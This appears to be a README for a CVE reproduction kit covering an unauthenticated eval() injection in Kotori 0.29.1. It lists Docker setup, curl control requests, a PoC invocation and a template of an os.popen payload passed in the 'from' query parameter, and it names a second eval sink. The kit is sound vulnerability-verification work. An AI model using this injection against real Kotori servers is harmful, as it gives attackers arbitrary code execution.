# Kotori 0.29.1 —— 复现镜像 + CVE-2026-160222 复现交付

本目录是交付根目录：一个 Kotori **0.29.1** 通用复现镜像（`role=repro`），以及
CVE-2026-160222（`get_timedelta()` 的 `eval()` 注入，经未认证 HTTP export data 端点的
`from`/`to` 查询参数执行任意 Python 代码）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、外部 tar 的 sha256/字节数、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 漏洞报告：`REPORT-CVE-2026-160222.md`
- PoC：`poc/cve-2026-160222.py`；证据：`evidence/CVE-2026-160222.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-160222-nvd-candidates.md`

## 镜像

- 交付镜像 tag：`kotori:0.29.1_night002`；digest：
  `sha256:775a8e3c3435969ba79526a7b061a1ef7b5553e489e2bbd1468425499e0829f0`；大小 141,994,299 字节（约 135 MiB）
- 构建：本地已有 Python 3.12（Debian trixie）底座 + 隔离 venv（`/opt/kotori-venv`）安装
  `kotori==0.29.1`（`--no-deps`）与最小运行期依赖（Twisted / pyramid / cornice / munch / arrow /
  python-dateutil / six / json-store / appdirs / docopt-ng / paho-mqtt / pymongo / pyinfluxql /
  setuptools<81）；未安装 pandas / matplotlib / plotnine / influxdb 等可选依赖。
- 瘦身（`repro-rebuild`）：before 247,466,349 → after 141,994,299 字节；手段包括隔离 venv 安装、
  `--no-cache-dir`、删 pip 缓存 / venv 内 pip / `__pycache__`、扁平化 rootfs 去除底座中与本复现无关的
  nltk 应用内容。审计字段由 `slim-audit.sh` 写入 `MANIFEST.json`。
- 构建文件与源码材料已归档到兄弟目录 `kotori_0.29.1_build_night002/`（不在交付目录内）。

## 导入镜像

交付 tar 位于交付目录之外（不随交付目录下发），校验以 `MANIFEST.json` 的
`image.tar_sha256` / `image.tar_bytes` 为准（`sha256sum` 对应外部 tar 文件比对）：

```bash
docker load -i <与 MANIFEST 的 image.tar_sha256 匹配的外部 tar 文件>
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':0\.29\.1_night002$' | head -1)
echo "$IMG"          # kotori:0.29.1_night002
```

## 启动

```bash
docker run -d --name kotori-160222-night002 \
  -p 127.0.0.1:28642:24642 \
  kotori:0.29.1_night002
# 约 1–2 秒就绪；看到 "Registering endpoint at path '/api/{realm:mqttkit-1}...'" 即可用
docker logs kotori-160222-night002 2>&1 | tail -5
docker port kotori-160222-night002   # 24642/tcp -> 127.0.0.1:28642
```

- 容器内 24642/tcp = Kotori HTTP（TwistedWeb），以非 root 用户 `kotori`（uid 1000）运行。
- 配置在镜像内 `/etc/kotori.ini`：`[kotori] http_listen=0.0.0.0 http_port=24642`，以及一个官方示例
  `http-api-export.ini` 风格的 HTTP Export API forwarder 应用（realm `mqttkit-1`，
  路由 `/api/{realm:mqttkit-1}/{network:.*}/{gateway:.*}/{node:.*}/{slot:(data|event)}.{suffix} [GET]`，
  transform 为 `WanBusStrategy.topology_to_storage` + `QueryTransformer.transform`）。
- 镜像未配置 InfluxDB（`[influxdb]` 段缺失），因此 export 请求在 eval 之后返回 HTTP 404
  `No data for query expression ...`；这不影响本漏洞（eval 发生在数据库查询之前）。
- **安全提示**：该 HTTP Export API 没有任何认证（这是 Kotori 的正常设计），实验镜像也未加任何前置鉴权；
  仅用于本地复现，**严禁将端口发布到公网或不可信网络**（默认不要用 `-P` 发布到所有接口，请只绑 `127.0.0.1`）。

## 一键验证（CVE-2026-160222）

```bash
# 对照 1：正常相对日期 -> 404，Target-Expression 为当前时间 -1h
curl -sS -i --noproxy '*' 'http://127.0.0.1:28642/api/mqttkit-1/net1/gw1/node1/data.csv?from=now-1h&to=now' | grep -i 'Target-Expression\|HTTP/'

# 对照 2：普通非法字符串 -> 400 Unknown expression（不被执行）
curl -sS -i --noproxy '*' 'http://127.0.0.1:28642/api/mqttkit-1/net1/gw1/node1/data.csv?from=notadate' | tail -3

# 触发：from 传 Python 表达式；响应 Target-Expression 的 time_begin 年份 = 1900 + nonce 首字节
REPRO_NONCE=manual-test-160222 python3 poc/cve-2026-160222.py --target http://127.0.0.1:28642
# 末行应为：REPRO_VERDICT: PASS ...
```

一体化抓包 + nonce 绑定 + 校验（需要 dumpcap，见插件 preflight）：

```bash
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-160222.py --project "$PWD" \
  --target http://127.0.0.1:28642 --cve CVE-2026-160222 \
  --capture-port 28642 --iface lo --update-manifest --force
# 末行：REPRO_VERIFY: PASS
```

## 已知现象与边界

- 触发 payload 的语义：`__import__('datetime').datetime(1900+int(__import__('os').popen("<shell 管道读 nonce 首字节>").read().strip()),1,2,3,4,5)`；
  服务端 `eval` 执行 `os.popen` 管道，将本次 nonce 首字节（`R`=82）写入 `time_begin` 年份（1982），
  并在 `Target-Expression` 响应头与 404 响应体中回显。
- 未验证的第二条 sink：`kotori/io/export/plot.py:228` 的 PNG 主题参数 `eval('theme_' + theme_name)`
  需要 InfluxDB 数据与 pandas/matplotlib/plotnine（本最小镜像未安装）。
- 未单独验证 `to` 参数（与 `from` 共用 `compute_daterange` 路径）；未对比修复版本。
- 容器日志里会出现 `Dataframe functions not available` / `No time-series database configured` 警告，
  属本最小镜像的预期现象。

## 交付文件清单

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（schema=1）：镜像 digest、外部 tar 校验和、CVE 条目、nonce、PCAP 绑定、瘦身审计 |
| `REPORT-CVE-2026-160222.md` | 复现报告（结论 PASS、前置条件、环境、步骤、PCAP 逐请求摘要、边界） |
| `poc/cve-2026-160222.py` | PoC（自包含，可重复运行，末行 `REPRO_VERDICT`） |
| `evidence/CVE-2026-160222.pcap` | 30 帧真实抓包（lo，filter `tcp port 28642`） |
| `evidence/SHA256SUMS` / `evidence/MAP.tsv` | PCAP 校验和与抓包溯源 |
| `docs/CVE-2026-160222-nvd-candidates.md` | NVD / CVE.org 关键词扩展检索结果 |
| `README.md` | 本文件 |

## STATUS

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160222 | PASS | 30 | evidence/CVE-2026-160222.pcap | poc/cve-2026-160222.py | REPORT-CVE-2026-160222.md | 未认证 GET /api/mqttkit-1/net1/gw1/node1/data.csv?from=<python> 触发 get_timedelta() eval：os.popen 读取 nonce 首字节(82) 后计算 time_begin=1982-01-02 03:04:05.000 并出现在 Target-Expression/404 响应体；对照 from=now-1h 正常解析、from=notadate 返回 400 未被执行 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
